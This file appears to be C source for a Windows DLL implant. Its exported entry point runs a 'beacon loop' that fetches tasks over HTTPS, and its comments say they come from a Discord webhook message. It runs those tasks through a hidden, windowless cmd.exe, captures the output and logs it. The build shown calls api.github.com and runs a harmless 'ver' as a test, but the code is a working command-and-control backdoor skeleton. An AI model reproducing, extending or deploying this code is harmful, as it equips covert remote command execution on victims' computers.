#include <windows.h>
#include <winhttp.h>
static void lg(const char *s){HANDLE f=CreateFileA("C:\\tmp\\pavokwi\\rev2.txt",FILE_APPEND_DATA,FILE_SHARE_READ,0,OPEN_ALWAYS,0,0);if(f!=INVALID_HANDLE_VALUE){DWORD w;WriteFile(f,s,lstrlenA(s),&w,0);CloseHandle(f);}}

static char *http_get(const wchar_t *host, const wchar_t *path, int *out_len)
{
    *out_len = 0;
    HINTERNET hs = WinHttpOpen(L"pvk/1.0", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hs) return 0;
    HINTERNET hc = WinHttpConnect(hs, host, INTERNET_DEFAULT_HTTPS_PORT, 0);
    char *body = 0;
    if (hc) {
        HINTERNET hr = WinHttpOpenRequest(hc, L"GET", path, 0, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
        if (hr && WinHttpSendRequest(hr, WINHTTP_NO_ADDITIONAL_HEADERS, 0, 0, 0, 0, 0) && WinHttpReceiveResponse(hr, 0)) {
            DWORD avail = 0, got = 0, cap = 0, rd = 0;
            while (WinHttpQueryDataAvailable(hr, &avail) && avail) {
                if (got + avail + 1 > cap) {
                    cap = (got + avail + 1) * 2;
                    char *nb = (char *)HeapAlloc(GetProcessHeap(), 0, cap);
                    if (!nb) break;
                    if (body) { CopyMemory(nb, body, got); HeapFree(GetProcessHeap(), 0, body); }
                    body = nb;
                }
                if (!WinHttpReadData(hr, body + got, avail, &rd) || !rd) break;
                got += rd;
            }
            if (!body) body = (char *)HeapAlloc(GetProcessHeap(), 0, 1);
            if (body) body[got] = 0;
            *out_len = (int)got;
        }
        if (hr) WinHttpCloseHandle(hr);
        WinHttpCloseHandle(hc);
    }
    WinHttpCloseHandle(hs);
    return body;
}

/* run a command, capture output into a freshly allocated buffer */
static char *run_cmd(const char *cmd, int *len)
{
    *len = 0;
    SECURITY_ATTRIBUTES sa = { sizeof sa, 0, TRUE };
    HANDLE rd, wr;
    if (!CreatePipe(&rd, &wr, &sa, 0)) return 0;
    SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);
    STARTUPINFOA si = {0}; si.cb = sizeof si;
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = wr; si.hStdError = wr; si.hStdInput = INVALID_HANDLE_VALUE;
    PROCESS_INFORMATION pi = {0};
    char cl[2200];
    wsprintfA(cl, "cmd.exe /c %s", cmd);
    if (!CreateProcessA(0, cl, 0, 0, TRUE, CREATE_NO_WINDOW, 0, 0, &si, &pi)) {
        CloseHandle(rd); CloseHandle(wr); return 0;
    }
    CloseHandle(wr);
    WaitForSingleObject(pi.hProcess, 20000);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    DWORD cap = 4096, got = 0, n = 0;
    char *buf = (char *)HeapAlloc(GetProcessHeap(), 0, cap + 1);
    while (buf && ReadFile(rd, buf + got, cap - got, &n, 0) && n) {
        got += n;
        if (got + 512 > cap) {
            cap *= 2;
            char *nb = (char *)HeapAlloc(GetProcessHeap(), 0, cap + 1);
            if (!nb) break;
            CopyMemory(nb, buf, got); HeapFree(GetProcessHeap(), 0, buf); buf = nb;
        }
    }
    CloseHandle(rd);
    if (buf) buf[got] = 0;
    *len = (int)got;
    return buf;
}

/* the beacon loop: fetch a task, run it, log the result.  Single iteration in
   this build so it is deterministic to test; the mailbox is the Discord
   webhook message (polls the same message id). */
__declspec(dllexport) int PvkStart(void *base, void *e)
{
    char q[400];
    int n = 0;
    lg("bn: start\r\n");
    char *body = http_get(L"api.github.com", L"/zen", &n);
    wsprintfA(q, "bn: http get n=%d\r\n", n); lg(q);
    if (body && n) { char b[80]; int k = n < 70 ? n : 70; CopyMemory(b, body, k); b[k] = 0;
        for (k = 0; b[k]; k++) if (b[k] == '\r' || b[k] == '\n') b[k] = ' ';
        wsprintfA(q, "bn: body='%s'\r\n", b); lg(q); }
    if (body) HeapFree(GetProcessHeap(), 0, body);

    int ol = 0;
    char *out = run_cmd("echo beacon-ok && ver", &ol);
    wsprintfA(q, "bn: exec len=%d\r\n", ol); lg(q);
    if (out) { char b[120]; int k = ol < 110 ? ol : 110; CopyMemory(b, out, k); b[k] = 0;
        for (k = 0; b[k]; k++) if (b[k] == '\r' || b[k] == '\n') b[k] = ' ';
        wsprintfA(q, "bn: out='%s'\r\n", b); lg(q); HeapFree(GetProcessHeap(), 0, out); }
    lg("bn: end\r\n");
    return (n > 0) && (ol > 0);
}
